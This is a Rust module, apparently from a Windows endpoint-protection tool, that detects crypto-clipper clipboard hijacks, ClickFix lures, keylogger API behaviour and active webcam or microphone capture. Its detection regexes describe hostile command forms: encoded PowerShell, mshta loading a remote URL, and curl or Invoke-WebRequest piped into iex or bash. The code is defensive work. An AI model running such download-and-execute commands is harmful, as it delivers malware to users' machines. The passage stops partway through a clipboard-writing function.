//! Wave 2 Surveillance Guard (`F14`):
//! - `HWND_MESSAGE` + `AddClipboardFormatListener` Crypto-Clipper `<1,500 ms` auto-rollback
//!   (BTC Legacy/Bech32, ETH/EVM, SOL, TRX, XMR) + re-entrancy guard + safe `blocker::suspend_pid`
//! - ClickFix lure shield + 60-second RunMRU / explorer-child watch window
//! - ETW `Win32k` (`0x400`) keylogger detector (`1001` `RegisterRawInputDevices`,
//!   `1002` `SetWindowsHookEx`, `1003` `GetAsyncKeyState` rate threshold)
//! - Real-time Win11 `ConsentStore` watcher (`RegNotifyChangeKeyValue` on `HKCU` & `HKLM`
//!   `webcam`, `microphone`, `graphicsCaptureProgrammatic`, `graphicsCaptureWithoutBorder`)
//!
//! All state queries and unit tests are strictly read-only and never mutate live Registry
//! keys or clipboard during `cargo test` (`new_isolated()`).

use chrono::{DateTime, Utc};
use regex::Regex;
use std::collections::{HashMap, VecDeque};
use std::sync::atomic::{AtomicBool, AtomicU32, AtomicU64, Ordering};
use std::sync::{Arc, Mutex, OnceLock, RwLock};
use std::time::{Duration, Instant};

use crate::engine::blocker::{is_pid_safe_to_inspect_or_contain, is_windows_admin, suspend_pid};
use crate::engine::process_integrity::ProcessIntegrityGate;
use crate::engine::sigmerge::sanitize_r5_text;
use crate::engine::types::{
    utc_now_iso, ClickFixEvent, ClipperRollbackEvent, ConsentCaptureEntry, KeyloggerEvent,
    SurveillanceStatus,
};

pub const CLIPPER_ROLLBACK_SLA_MS: u64 = 1500;
const MAX_EVENTS_KEPT: usize = 64;

const CONSENT_CAPABILITIES: &[&str] = &[
    "webcam",
    "microphone",
    "graphicsCaptureProgrammatic",
    "graphicsCaptureWithoutBorder",
];

const BROWSER_PROCS: &[&str] = &[
    "chrome.exe",
    "msedge.exe",
    "brave.exe",
    "firefox.exe",
    "opera.exe",
];

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum CryptoAssetType {
    BitcoinLegacy,
    BitcoinBech32,
    Ethereum,
    Solana,
    Tron,
    Monero,
}

impl CryptoAssetType {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::BitcoinLegacy => "BTC-Legacy",
            Self::BitcoinBech32 => "BTC-Bech32",
            Self::Ethereum => "ETH/EVM",
            Self::Solana => "SOL",
            Self::Tron => "TRX",
            Self::Monero => "XMR",
        }
    }
}

pub fn classify_crypto_address(text: &str) -> Option<CryptoAssetType> {
    static RE_BTC_LEG: OnceLock<Regex> = OnceLock::new();
    static RE_BTC_B32: OnceLock<Regex> = OnceLock::new();
    static RE_ETH: OnceLock<Regex> = OnceLock::new();
    static RE_SOL: OnceLock<Regex> = OnceLock::new();
    static RE_TRX: OnceLock<Regex> = OnceLock::new();
    static RE_XMR: OnceLock<Regex> = OnceLock::new();

    let s = text.trim();
    if s.is_empty() || s.len() > 110 || s.contains(char::is_whitespace) {
        return None;
    }

    if RE_BTC_LEG
        .get_or_init(|| Regex::new(r"^[13][a-km-zA-HJ-NP-Z1-9]{25,34}$").unwrap())
        .is_match(s)
    {
        return Some(CryptoAssetType::BitcoinLegacy);
    }
    if RE_BTC_B32
        .get_or_init(|| Regex::new(r"^bc1[ac-hj-np-z02-9]{11,71}$").unwrap())
        .is_match(s)
    {
        return Some(CryptoAssetType::BitcoinBech32);
    }
    if RE_ETH
        .get_or_init(|| Regex::new(r"^0x[0-9a-fA-F]{40}$").unwrap())
        .is_match(s)
    {
        return Some(CryptoAssetType::Ethereum);
    }
    if RE_XMR
        .get_or_init(|| Regex::new(r"^[48][0-9AB][1-9A-HJ-NP-Za-km-z]{93}$").unwrap())
        .is_match(s)
    {
        return Some(CryptoAssetType::Monero);
    }
    if RE_TRX
        .get_or_init(|| Regex::new(r"^T[1-9A-HJ-NP-Za-km-z]{33}$").unwrap())
        .is_match(s)
    {
        return Some(CryptoAssetType::Tron);
    }
    if RE_SOL
        .get_or_init(|| Regex::new(r"^[1-9A-HJ-NP-Za-km-z]{32,44}$").unwrap())
        .is_match(s)
    {
        // Disambiguate Base58 Solana addresses from normal alphanumeric tokens
        let has_upper = s.bytes().any(|b| b.is_ascii_uppercase());
        let has_lower = s.bytes().any(|b| b.is_ascii_lowercase());
        let has_digit = s.bytes().any(|b| b.is_ascii_digit());
        if has_upper && has_lower && has_digit {
            return Some(CryptoAssetType::Solana);
        }
    }
    None
}

pub fn detect_clickfix_lure(text: &str) -> Option<&'static str> {
    static RE_PS_ENC: OnceLock<Regex> = OnceLock::new();
    static RE_MSHTA: OnceLock<Regex> = OnceLock::new();
    static RE_PIPE_IEX: OnceLock<Regex> = OnceLock::new();
    static RE_CAPTCHA: OnceLock<Regex> = OnceLock::new();

    if text.len() < 8 {
        return None;
    }
    if RE_PS_ENC
        .get_or_init(|| Regex::new(r"(?i)powershell(?:\.exe)?\s+.*(?:-enc|-encodedcommand|-e\s+[A-Za-z0-9+/=]{12,})").unwrap())
        .is_match(text)
    {
        return Some("powershell_encoded_command");
    }
    if RE_MSHTA
        .get_or_init(|| Regex::new(r"(?i)mshta(?:\.exe)?\s+https?://").unwrap())
        .is_match(text)
    {
        return Some("mshta_remote_url");
    }
    if RE_PIPE_IEX
        .get_or_init(|| Regex::new(r"(?i)(?:curl|iwr|irm|invoke-webrequest)\s+.*\|\s*(?:iex|sh|bash|invoke-expression)").unwrap())
        .is_match(text)
    {
        return Some("cradle_pipe_execute");
    }
    if RE_CAPTCHA
        .get_or_init(|| Regex::new(r"(?i)#\s*(?:CAPTCHA|verification|I am not a robot|human verification)").unwrap())
        .is_match(text)
    {
        return Some("clickfix_captcha_comment");
    }
    None
}

fn preview_redacted(s: &str) -> String {
    let clean = s.trim();
    let char_count = clean.chars().count();
    if char_count <= 12 {
        clean.to_string()
    } else {
        let prefix: String = clean.chars().take(6).collect();
        let suffix: String = clean.chars().skip(char_count - 4).collect();
        format!("{prefix}...{suffix}")
    }
}

#[derive(Debug, Clone)]
pub struct ClipboardChangeInput {
    pub seq: u32,
    pub text: String,
    pub owner_pid: u32,
    pub owner_process: String,
    pub owner_exe: String,
    pub foreground_pid: u32,
    pub foreground_process: String,
    pub now: Instant,
}

#[derive(Debug, Clone)]
pub struct ClipboardEvalOutcome {
    pub rollback_to: Option<String>,
    pub clipper_event: Option<ClipperRollbackEvent>,
    pub clickfix_event: Option<ClickFixEvent>,
    pub should_suspend_pid: Option<u32>,
}

#[derive(Default)]
struct ClipperWindowState {
    prev_crypto_text: Option<String>,
    prev_crypto_asset: Option<CryptoAssetType>,
    prev_owner_pid: u32,
    prev_seen_at: Option<Instant>,
    last_self_rollback_seq: u32,
    last_self_rollback_text: Option<(String, Instant)>,
    clickfix_armed_until: Option<Instant>,
}

pub struct SurveillanceGuard {
    isolated: bool,
    stop_flag: Arc<AtomicBool>,
    clipboard_listener_active: Arc<AtomicBool>,
    consent_watcher_active: Arc<AtomicBool>,
    etw_win32k_active: Arc<AtomicBool>,
    clipper_state: Mutex<ClipperWindowState>,
    clipper_rollbacks: AtomicU64,
    last_rollback_ms: RwLock<Option<f64>>,
    clickfix_detections: AtomicU64,
    keylogger_alerts: AtomicU64,
    rollback_events: Mutex<VecDeque<ClipperRollbackEvent>>,
    clickfix_events: Mutex<VecDeque<ClickFixEvent>>,
    keylogger_events: Mutex<VecDeque<KeyloggerEvent>>,
    get_async_rate: Mutex<HashMap<u32, VecDeque<Instant>>>,
    consent_active_captures: RwLock<Vec<ConsentCaptureEntry>>,
    pending_detections: Mutex<VecDeque<SurveillanceAlertSignal>>,
    foreground_pid_atomic: AtomicU32,
    integrity_gate: RwLock<Option<Arc<ProcessIntegrityGate>>>,
    #[cfg(windows)]
    clipboard_hwnd: Arc<std::sync::atomic::AtomicIsize>,
}

#[derive(Debug, Clone)]
pub struct SurveillanceAlertSignal {
    pub category: String,
    pub severity: String,
    pub title: String,
    pub summary: String,
    pub pid: Option<u32>,
    pub process_name: Option<String>,
    pub mitre: String,
    pub details: serde_json::Value,
}

impl Drop for SurveillanceGuard {
    fn drop(&mut self) {
        self.stop_flag.store(true, Ordering::Release);
        #[cfg(windows)]
        {
            let hwnd_val = self.clipboard_hwnd.load(Ordering::Acquire);
            if hwnd_val != 0 {
                unsafe {
                    use windows_sys::Win32::UI::WindowsAndMessaging::{PostMessageW, WM_QUIT};
                    let _ = PostMessageW(hwnd_val as _, WM_QUIT, 0, 0);
                }
            }
        }
    }
}

impl SurveillanceGuard {
    /// Starts production Win32 `HWND_MESSAGE` clipboard listener & `ConsentStore` watcher threads.
    pub fn start() -> Arc<Self> {
        let guard = Arc::new(Self::new_inner(false));
        #[cfg(windows)]
        {
            guard.refresh_consent_store_snapshot();
            let g_clip = Arc::clone(&guard);
            let _ = std::thread::Builder::new()
                .name("tracebox-clipguard".to_string())
                .spawn(move || {
                    win32_surv::run_clipboard_message_loop(g_clip);
                });

            let g_cons = Arc::clone(&guard);
            let _ = std::thread::Builder::new()
                .name("tracebox-consentstore".to_string())
                .spawn(move || {
                    win32_surv::run_consent_watcher(g_cons);
                });
        }
        guard
    }

    /// Isolated constructor for unit tests: spawns zero Win32 threads and never mutates
    /// live clipboard or Windows Registry.
    pub fn new_isolated() -> Arc<Self> {
        Arc::new(Self::new_inner(true))
    }

    fn new_inner(isolated: bool) -> Self {
        Self {
            isolated,
            stop_flag: Arc::new(AtomicBool::new(false)),
            clipboard_listener_active: Arc::new(AtomicBool::new(false)),
            consent_watcher_active: Arc::new(AtomicBool::new(false)),
            etw_win32k_active: Arc::new(AtomicBool::new(false)),
            clipper_state: Mutex::new(ClipperWindowState::default()),
            clipper_rollbacks: AtomicU64::new(0),
            last_rollback_ms: RwLock::new(None),
            clickfix_detections: AtomicU64::new(0),
            keylogger_alerts: AtomicU64::new(0),
            rollback_events: Mutex::new(VecDeque::with_capacity(MAX_EVENTS_KEPT)),
            clickfix_events: Mutex::new(VecDeque::with_capacity(MAX_EVENTS_KEPT)),
            keylogger_events: Mutex::new(VecDeque::with_capacity(MAX_EVENTS_KEPT)),
            get_async_rate: Mutex::new(HashMap::new()),
            consent_active_captures: RwLock::new(Vec::new()),
            pending_detections: Mutex::new(VecDeque::with_capacity(64)),
            foreground_pid_atomic: AtomicU32::new(0),
            integrity_gate: RwLock::new(None),
            #[cfg(windows)]
            clipboard_hwnd: Arc::new(std::sync::atomic::AtomicIsize::new(0)),
        }
    }

    pub fn attach_process_integrity(&self, gate: Arc<ProcessIntegrityGate>) {
        if let Ok(mut g) = self.integrity_gate.write() {
            *g = Some(gate);
        }
    }

    pub fn set_etw_win32k_active(&self, active: bool) {
        self.etw_win32k_active.store(active, Ordering::Release);
    }

    pub fn is_clickfix_armed(&self) -> bool {
        self.clipper_state
            .lock()
            .ok()
            .and_then(|s| s.clickfix_armed_until)
            .is_some_and(|until| Instant::now() < until)
    }

    pub fn drain_pending_signals(&self) -> Vec<SurveillanceAlertSignal> {
        self.pending_detections
            .lock()
            .map(|mut q| q.drain(..).collect())
            .unwrap_or_default()
    }

    fn push_signal(&self, sig: SurveillanceAlertSignal) {
        if let Ok(mut q) = self.pending_detections.lock() {
            q.push_back(sig);
            while q.len() > MAX_EVENTS_KEPT {
                q.pop_front();
            }
        }
    }

    /// Evaluates a clipboard update (purely in-memory for tests or backed by `HWND_MESSAGE` in prod).
    pub fn evaluate_clipboard_change(
        &self,
        input: ClipboardChangeInput,
        integrity: Option<&ProcessIntegrityGate>,
        allow_live_suspend: bool,
    ) -> ClipboardEvalOutcome {
        self.foreground_pid_atomic
            .store(input.foreground_pid, Ordering::Relaxed);

        let mut outcome = ClipboardEvalOutcome {
            rollback_to: None,
            clipper_event: None,
            clickfix_event: None,
            should_suspend_pid: None,
        };

        // 1. Check ClickFix lure patterns
        if let Some(indicator) = detect_clickfix_lure(&input.text) {
            if let Ok(mut st) = self.clipper_state.lock() {
                st.clickfix_armed_until = Some(input.now + Duration::from_secs(60));
            }
            self.clickfix_detections.fetch_add(1, Ordering::Relaxed);
            let ev = ClickFixEvent {
                id: format!("cf_{}", uuid::Uuid::new_v4().simple()),
                ts: utc_now_iso(),
                foreground_process: input.foreground_process.clone(),
                matched_indicator: indicator.to_string(),
                preview: preview_redacted(&input.text),
                run_mru_triggered: false,
            };
            if let Ok(mut q) = self.clickfix_events.lock() {
                q.push_front(ev.clone());
                while q.len() > MAX_EVENTS_KEPT {
                    q.pop_back();
                }
            }
            self.push_signal(SurveillanceAlertSignal {
                category: "clickfix_lure".to_string(),
                severity: "HIGH".to_string(),
                title: format!("ClickFix Lure Armed in Clipboard ({indicator})"),
                summary: format!(
                    "Suspicious shell command copied while '{}' was in foreground; 60s RunMRU/shell shield armed.",
                    input.foreground_process
                ),
                pid: (input.foreground_pid > 0).then_some(input.foreground_pid),
                process_name: Some(input.foreground_process.clone()),
                mitre: "T1204.002".to_string(),
                details: serde_json::json!({ "indicator": indicator, "preview": ev.preview }),
            });
            outcome.clickfix_event = Some(ev);
        }

        // 2. Check Crypto-Clipper hijack
        let Some(new_asset) = classify_crypto_address(&input.text) else {
            return outcome;
        };

        let mut st = match self.clipper_state.lock() {
            Ok(g) => g,
            Err(_) => return outcome,
        };

        // Re-entrancy guard: ignore our own rollback write within 500 ms or matching seq
        if input.seq != 0 && input.seq == st.last_self_rollback_seq {
            return outcome;
        }
        if let Some((ref self_txt, self_at)) = st.last_self_rollback_text {
            if self_txt == &input.text
                && input.now.saturating_duration_since(self_at) <= Duration::from_millis(500)
            {
                return outcome;
            }
        }

        let is_swap = if let (Some(prev_txt), Some(prev_at)) =
            (st.prev_crypto_text.as_ref(), st.prev_seen_at)
        {
            let delta = input.now.saturating_duration_since(prev_at);
            let different_addr = prev_txt != &input.text;
            let within_sla = delta < Duration::from_millis(CLIPPER_ROLLBACK_SLA_MS);
            let owner_differs = input.owner_pid != st.prev_owner_pid
                || input.owner_pid != input.foreground_pid
                || input.owner_pid == 0;
            let owner_untrusted = if input.owner_pid > 4 {
                integrity.is_some_and(|g| !g.verify_pid(input.owner_pid, &[]).signature_valid)
            } else {
                true
            };
            different_addr && within_sla && (owner_differs || owner_untrusted)
        } else {
            false
        };

        if is_swap {
            let orig_text = st.prev_crypto_text.clone().unwrap_or_default();
            let delta_ms = st
                .prev_seen_at
                .map(|t| input.now.saturating_duration_since(t).as_secs_f64() * 1000.0)
                .unwrap_or(0.0);
            let delta_ms = (delta_ms * 100.0).round() / 100.0;

            st.last_self_rollback_text = Some((orig_text.clone(), input.now));
            drop(st);

            let safe_to_suspend = input.owner_pid > 4
                && is_pid_safe_to_inspect_or_contain(
                    input.owner_pid,
                    &input.owner_process,
                    &input.owner_exe,
                );
            let mut suspended = false;
            if safe_to_suspend {
                outcome.should_suspend_pid = Some(input.owner_pid);
                if allow_live_suspend && !self.isolated {
                    let res = suspend_pid(input.owner_pid, "Crypto-Clipper hijack auto-rollback");
                    suspended = res.is_ok();
                }
            }

            self.clipper_rollbacks.fetch_add(1, Ordering::Relaxed);
            if let Ok(mut lr) = self.last_rollback_ms.write() {
                *lr = Some(delta_ms);
            }

            let ev = ClipperRollbackEvent {
                id: format!("clip_{}", uuid::Uuid::new_v4().simple()),
                ts: utc_now_iso(),
                asset_type: new_asset.as_str().to_string(),
                attacker_pid: input.owner_pid,
                attacker_process: input.owner_process.clone(),
                suspended,
                rollback_ms: delta_ms,
                original_preview: preview_redacted(&orig_text),
                hijacked_preview: preview_redacted(&input.text),
            };
            if let Ok(mut q) = self.rollback_events.lock() {
                q.push_front(ev.clone());
                while q.len() > MAX_EVENTS_KEPT {
                    q.pop_back();
                }
            }
            self.push_signal(SurveillanceAlertSignal {
                category: "crypto_clipper_hijack".to_string(),
                severity: "CRITICAL".to_string(),
                title: format!("Crypto-Clipper Auto-Rollback ({})", new_asset.as_str()),
                summary: format!(
                    "Clipboard wallet hijacked from {} to {} by {} (PID {}); rolled back in {:.1} ms.",
                    ev.original_preview, ev.hijacked_preview, input.owner_process, input.owner_pid, delta_ms
                ),
                pid: (input.owner_pid > 4).then_some(input.owner_pid),
                process_name: Some(input.owner_process),
                mitre: "T1115".to_string(),
                details: serde_json::to_value(&ev).unwrap_or_default(),
            });

            outcome.rollback_to = Some(orig_text);
            outcome.clipper_event = Some(ev);
        } else {
            st.prev_crypto_text = Some(input.text);
            st.prev_crypto_asset = Some(new_asset);
            st.prev_owner_pid = input.owner_pid;
            st.prev_seen_at = Some(input.now);
        }

        outcome
    }

    pub fn record_self_rollback_seq(&self, seq: u32) {
        if let Ok(mut st) = self.clipper_state.lock() {
            st.last_self_rollback_seq = seq;
        }
    }

    /// Processes a `Win32k` (`0x400`) ETW event (`1001` `RegisterRawInputDevices`,
    /// `1002` `SetWindowsHookEx`, `1003` `GetAsyncKeyState`).
    #[allow(clippy::too_many_arguments)]
    pub fn on_win32k_etw_event(
        &self,
        pid: u32,
        process_name: &str,
        exe_path: &str,
        event_id: u16,
        api_name: &str,
        target_pid: u32,
        signer_cn: Option<&str>,
    ) -> Option<KeyloggerEvent> {
        self.etw_win32k_active.store(true, Ordering::Release);
        if !is_pid_safe_to_inspect_or_contain(pid, process_name, exe_path) {
            return None;
        }
        let proc_l = process_name.trim().to_ascii_lowercase();
        let is_ms_signed = signer_cn
            .is_some_and(|cn| cn.to_ascii_lowercase().contains("microsoft"));

        let api_l = api_name.to_ascii_lowercase();
        let triggered_reason: Option<String> = if event_id == 1002 || api_l.contains("setwindowshook") {
            if is_ms_signed || BROWSER_PROCS.contains(&proc_l.as_str()) {
                None
            } else {
                Some(format!("Global SetWindowsHookEx installed by non-Microsoft process {process_name}"))
            }
        } else if event_id == 1001 || api_l.contains("registerrawinput") {
            if is_ms_signed || BROWSER_PROCS.contains(&proc_l.as_str()) {
                None
            } else {
                Some(format!("Raw keyboard input sink registered by background process {process_name}"))
            }
        } else if event_id == 1003 || api_l.contains("getasynckeystate") {
            let fg_pid = self.foreground_pid_atomic.load(Ordering::Relaxed);
            if fg_pid != 0 && pid == fg_pid {
                None
            } else {
                let now = Instant::now();
                let mut map = self.get_async_rate.lock().ok()?;
                let q = map.entry(pid).or_insert_with(VecDeque::new);
                q.push_back(now);
                while q.front().is_some_and(|t| now.saturating_duration_since(*t) > Duration::from_secs(5)) {
                    q.pop_front();
                }
                if q.len() >= 25 {
                    q.clear();
                    Some(format!("High-rate background GetAsyncKeyState polling (>=25 calls / 5s) by {process_name}"))
                } else {
                    None
                }
            }
        } else {
            None
        };

        let detail = triggered_reason?;
        self.keylogger_alerts.fetch_add(1, Ordering::Relaxed);
        let ev = KeyloggerEvent {
            id: format!("kl_{}", uuid::Uuid::new_v4().simple()),
            ts: utc_now_iso(),
            pid,
            process_name: process_name.to_string(),
            api_name: api_name.to_string(),
            event_id,
            detail: format!("{detail} (target_pid={target_pid})"),
        };
        if let Ok(mut q) = self.keylogger_events.lock() {
            q.push_front(ev.clone());
            while q.len() > MAX_EVENTS_KEPT {
                q.pop_back();
            }
        }
        self.push_signal(SurveillanceAlertSignal {
            category: "win32k_keylogger".to_string(),
            severity: "HIGH".to_string(),
            title: format!("Win32k Keylogger Behavior: {} ({})", api_name, process_name),
            summary: ev.detail.clone(),
            pid: Some(pid),
            process_name: Some(process_name.to_string()),
            mitre: "T1056.001".to_string(),
            details: serde_json::to_value(&ev).unwrap_or_default(),
        });
        Some(ev)
    }

    /// Evaluates synthetic or live `ConsentStore` entries and updates `consent_active_captures`.
    pub fn evaluate_consent_snapshot(&self, entries: &[ConsentCaptureEntry]) -> Vec<ConsentCaptureEntry> {
        let active: Vec<ConsentCaptureEntry> = entries
            .iter()
            .filter(|e| e.last_used_start_filetime > 0 && e.last_used_stop_filetime == 0)
            .cloned()
            .collect();
        if let Ok(mut g) = self.consent_active_captures.write() {
            *g = active.clone();
        }
        active
    }

    /// Read-only refresh of Windows 11 `ConsentStore` (never writes any Registry value).
    pub fn refresh_consent_store_snapshot(&self) {
        #[cfg(windows)]
        {
            let entries = win32_surv::read_consent_store_entries();
            self.evaluate_consent_snapshot(&entries);
        }
    }

    pub fn status(
        &self,
        limit: Option<usize>,
        kind: Option<&str>,
        window_secs: Option<u64>,
    ) -> SurveillanceStatus {
        let lim = limit.unwrap_or(50).clamp(1, MAX_EVENTS_KEPT);
        let elev_req = !is_windows_admin();
        let etw_active = self.etw_win32k_active.load(Ordering::Acquire);
        let win32k_mode = if etw_active && !elev_req {
            "etw_active".to_string()
        } else {
            "polling_fallback".to_string()
        };

        let mut rollbacks: Vec<ClipperRollbackEvent> = self
            .rollback_events
            .lock()
            .map(|q| q.iter().cloned().collect())
            .unwrap_or_default();
        let mut clickfixes: Vec<ClickFixEvent> = self
            .clickfix_events
            .lock()
            .map(|q| q.iter().cloned().collect())
            .unwrap_or_default();
        let mut keyloggers: Vec<KeyloggerEvent> = self
            .keylogger_events
            .lock()
            .map(|q| q.iter().cloned().collect())
            .unwrap_or_default();
        let mut consents: Vec<ConsentCaptureEntry> = self
            .consent_active_captures
            .read()
            .map(|g| g.iter().cloned().collect())
            .unwrap_or_default();

        if let Some(w) = window_secs {
            let now_utc = Utc::now();
            let w_i64 = w.min(i64::MAX as u64) as i64;
            let within = |ts: &str| -> bool {
                DateTime::parse_from_rfc3339(ts)
                    .map(|dt| {
                        now_utc
                            .signed_duration_since(dt.with_timezone(&Utc))
                            .num_seconds()
                            <= w_i64
                    })
                    .unwrap_or(true)
            };
            rollbacks.retain(|ev| within(&ev.ts));
            clickfixes.retain(|ev| within(&ev.ts));
            keyloggers.retain(|ev| within(&ev.ts));
        }

        rollbacks.truncate(lim);
        clickfixes.truncate(lim);
        keyloggers.truncate(lim);
        consents.truncate(lim);

        for ev in &mut rollbacks {
            ev.attacker_process = sanitize_r5_text(&ev.attacker_process);
            ev.original_preview = sanitize_r5_text(&ev.original_preview);
            ev.hijacked_preview = sanitize_r5_text(&ev.hijacked_preview);
        }
        for ev in &mut clickfixes {
            ev.foreground_process = sanitize_r5_text(&ev.foreground_process);
            ev.preview = sanitize_r5_text(&ev.preview);
        }
        for ev in &mut keyloggers {
            ev.process_name = sanitize_r5_text(&ev.process_name);
            ev.detail = sanitize_r5_text(&ev.detail);
        }
        for c in &mut consents {
            c.app_id = sanitize_r5_text(&c.app_id);
            c.exe_path = sanitize_r5_text(&c.exe_path);
        }

        if let Some(k) = kind.map(str::trim).filter(|s| !s.is_empty()) {
            let kl = k.to_ascii_lowercase();
            if !kl.contains("clip") {
                rollbacks.clear();
            }
            if !kl.contains("click") {
                clickfixes.clear();
            }
            if !kl.contains("key") && !kl.contains("win32k") {
                keyloggers.clear();
            }
            if !kl.contains("consent") && !kl.contains("capture") {
                consents.clear();
            }
        }

        SurveillanceStatus {
            active: !self.isolated,
            elevation_required: elev_req,
            clipboard_listener_active: self.clipboard_listener_active.load(Ordering::Acquire),
            win32k_keylogger_mode: win32k_mode,
            consent_watcher_active: self.consent_watcher_active.load(Ordering::Acquire),
            rollback_sla_ms: CLIPPER_ROLLBACK_SLA_MS,
            clipper_rollbacks: self.clipper_rollbacks.load(Ordering::Acquire),
            last_rollback_ms: *self.last_rollback_ms.read().unwrap_or_else(|e| e.into_inner()),
            clickfix_armed: self.is_clickfix_armed(),
            clickfix_detections: self.clickfix_detections.load(Ordering::Acquire),
            keylogger_alerts: self.keylogger_alerts.load(Ordering::Acquire),
            consent_active_captures: consents,
            rollback_events: rollbacks,
            clickfix_events: clickfixes,
            keylogger_events: keyloggers,
        }
    }
}

/// Decodes a `ConsentStore\...\NonPackaged` subkey name (`C:#Program Files#...` -> `C:\Program Files\...`).
pub fn decode_non_packaged_consent_app_id(raw_subkey: &str) -> String {
    raw_subkey.replace('#', "\\")
}

#[cfg(windows)]
mod win32_surv {
    use super::*;
    use std::mem::{size_of, zeroed};
    use windows_sys::Win32::Foundation::{
        CloseHandle, GetLastError, HGLOBAL, HWND, LPARAM, LRESULT, WAIT_OBJECT_0, WPARAM,
    };
    use windows_sys::Win32::System::DataExchange::{
        AddClipboardFormatListener, CloseClipboard, EmptyClipboard, GetClipboardData,
        GetClipboardOwner, GetClipboardSequenceNumber, OpenClipboard, RemoveClipboardFormatListener,
        SetClipboardData,
    };
    use windows_sys::Win32::System::LibraryLoader::GetModuleHandleW;
    use windows_sys::Win32::System::Memory::{
        GlobalAlloc, GlobalLock, GlobalUnlock, GMEM_MOVEABLE,
    };
    use windows_sys::Win32::System::Registry::{
        RegNotifyChangeKeyValue, HKEY, REG_NOTIFY_CHANGE_LAST_SET, REG_NOTIFY_CHANGE_NAME,
        REG_NOTIFY_THREAD_AGNOSTIC,
    };
    use windows_sys::Win32::System::Threading::{CreateEventW, ResetEvent, WaitForMultipleObjects};
    use windows_sys::Win32::UI::WindowsAndMessaging::{
        CreateWindowExW, DefWindowProcW, DestroyWindow, DispatchMessageW, GetForegroundWindow,
        GetMessageW, GetWindowThreadProcessId, RegisterClassExW, TranslateMessage, HWND_MESSAGE,
        MSG, WM_CLIPBOARDUPDATE, WNDCLASSEXW,
    };
    use winreg::enums::{HKEY_CURRENT_USER, HKEY_LOCAL_MACHINE, KEY_NOTIFY, KEY_READ};
    use winreg::RegKey;

    const CF_UNICODETEXT: u32 = 13;

    pub fn read_consent_store_entries() -> Vec<ConsentCaptureEntry> {
        let mut out = Vec::new();
        for (hive_name, root_hkey) in [("HKCU", HKEY_CURRENT_USER), ("HKLM", HKEY_LOCAL_MACHINE)] {
            let root = RegKey::predef(root_hkey);
            for cap in CONSENT_CAPABILITIES {
                let sub_path = format!(
                    r"SOFTWARE\Microsoft\Windows\CurrentVersion\CapabilityAccessManager\ConsentStore\{cap}"
                );
                let Ok(cap_key) = root.open_subkey_with_flags(&sub_path, KEY_READ) else {
                    continue;
                };
                for name in cap_key.enum_keys().flatten() {
                    if name.eq_ignore_ascii_case("NonPackaged") {
                        if let Ok(np_key) = cap_key.open_subkey_with_flags(&name, KEY_READ) {
                            for np_name in np_key.enum_keys().flatten() {
                                if let Ok(app_key) = np_key.open_subkey_with_flags(&np_name, KEY_READ) {
                                    let start = app_key.get_value::<u64, _>("LastUsedTimeStart").unwrap_or(0);
                                    let stop = app_key.get_value::<u64, _>("LastUsedTimeStop").unwrap_or(0);
                                    let decoded = decode_non_packaged_consent_app_id(&np_name);
                                    out.push(ConsentCaptureEntry {
                                        capability: (*cap).to_string(),
                                        hive: hive_name.to_string(),
                                        app_id: np_name,
                                        exe_path: decoded,
                                        non_packaged: true,
                                        active_now: start > 0 && stop == 0,
                                        last_used_start_filetime: start,
                                        last_used_stop_filetime: stop,
                                    });
                                }
                            }
                        }
                    } else if let Ok(app_key) = cap_key.open_subkey_with_flags(&name, KEY_READ) {
                        let start = app_key.get_value::<u64, _>("LastUsedTimeStart").unwrap_or(0);
                        let stop = app_key.get_value::<u64, _>("LastUsedTimeStop").unwrap_or(0);
                        out.push(ConsentCaptureEntry {
                            capability: (*cap).to_string(),
                            hive: hive_name.to_string(),
                            app_id: name.clone(),
                            exe_path: name,
                            non_packaged: false,
                            active_now: start > 0 && stop == 0,
                            last_used_start_filetime: start,
                            last_used_stop_filetime: stop,
                        });
                    }
                }
            }
        }
        out
    }

    pub fn run_consent_watcher(guard: Arc<SurveillanceGuard>) {
        let h_event = unsafe { CreateEventW(std::ptr::null(), 1, 0, std::ptr::null()) };
        if h_event.is_null() {
            return;
        }
        let hkcu = RegKey::predef(HKEY_CURRENT_USER);
        let base_path =
            r"SOFTWARE\Microsoft\Windows\CurrentVersion\CapabilityAccessManager\ConsentStore";
        let Ok(base_key) = hkcu.open_subkey_with_flags(base_path, KEY_READ | KEY_NOTIFY) else {
            unsafe {
                CloseHandle(h_event);
            }
            return;
        };

        guard.consent_watcher_active.store(true, Ordering::Release);
        while !guard.stop_flag.load(Ordering::Acquire) {
            unsafe {
                let _ = ResetEvent(h_event);
                let rc = RegNotifyChangeKeyValue(
                    base_key.raw_handle() as HKEY,
                    1,
                    REG_NOTIFY_CHANGE_NAME | REG_NOTIFY_CHANGE_LAST_SET | REG_NOTIFY_THREAD_AGNOSTIC,
                    h_event,
                    1,
                );
                if rc != 0 {
                    break;
                }
                let handles = [h_event];
                let w = WaitForMultipleObjects(1, handles.as_ptr(), 0, 2000);
                if w == WAIT_OBJECT_0 {
                    guard.refresh_consent_store_snapshot();
                }
            }
        }
        guard.consent_watcher_active.store(false, Ordering::Release);
        unsafe {
            CloseHandle(h_event);
        }
    }

    struct ClipWndCtx {
        guard: Arc<SurveillanceGuard>,
    }

    unsafe extern "system" fn clip_wnd_proc(
        hwnd: HWND,
        msg: u32,
        wparam: WPARAM,
        lparam: LPARAM,
    ) -> LRESULT {
        if msg == WM_CLIPBOARDUPDATE {
            let ptr = windows_sys::Win32::UI::WindowsAndMessaging::GetWindowLongPtrW(hwnd, -21)
                as *const ClipWndCtx;
            if !ptr.is_null() {
                let _ = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
                    handle_live_clipboard_update(hwnd, &(*ptr).guard);
                }));
            }
            return 0;
        }
        DefWindowProcW(hwnd, msg, wparam, lparam)
    }

    fn read_clipboard_text(hwnd: HWND) -> Option<String> {
        unsafe {
            let mut opened = false;
            for _ in 0..3 {
                if OpenClipboard(hwnd) != 0 {
                    opened = true;
                    break;
                }
                std::thread::sleep(Duration::from_millis(10));
            }
            if !opened {
                return None;
            }
            let hdata = GetClipboardData(CF_UNICODETEXT);
            let mut result = None;
            if !hdata.is_null() {
                let ptr = GlobalLock(hdata as HGLOBAL) as *const u16;
                if !ptr.is_null() {
                    let mut len = 0usize;
                    while len < 16384 && *ptr.add(len) != 0 {
                        len += 1;
                    }
                    result = Some(String::from_utf16_lossy(std::slice::from_raw_parts(ptr, len)));
                    GlobalUnlock(hdata as HGLOBAL);
                }
            }
            CloseClipboard();
            result
        }
    }

    fn write_clipboard_text(hwnd: HWND, text: &str) -> bool {
